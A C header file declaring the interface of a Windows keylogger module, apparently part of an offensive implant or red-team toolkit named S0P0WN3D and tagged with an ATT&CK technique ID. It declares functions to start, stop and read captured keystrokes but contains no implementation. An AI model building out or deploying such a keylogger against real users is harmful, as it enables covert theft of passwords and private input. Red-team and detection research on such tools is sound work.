/*
 * keylog.h — Keyboard Logger (M5)
 *
 * Low-level keyboard hook via SetWindowsHookEx.
 * Runs in a background thread with its own message pump.
 *
 * ATT&CK: T1056.001 (Input Capture: Keylogging)
 */

#ifndef S0P0WN3D_KEYLOG_H
#define S0P0WN3D_KEYLOG_H

#include <stddef.h>

/*
 * Start the keylogger in a background thread.
 * Returns 0 on success, -1 if already running or on error.
 */
int keylog_start(void);

/*
 * Stop the keylogger thread.
 * Returns 0 on success, -1 if not running.
 */
int keylog_stop(void);

/*
 * Read captured keystrokes into output buffer and clear the internal buffer.
 * Returns the number of characters read.
 */
int keylog_read(char *output, size_t output_size);

#endif /* S0P0WN3D_KEYLOG_H */
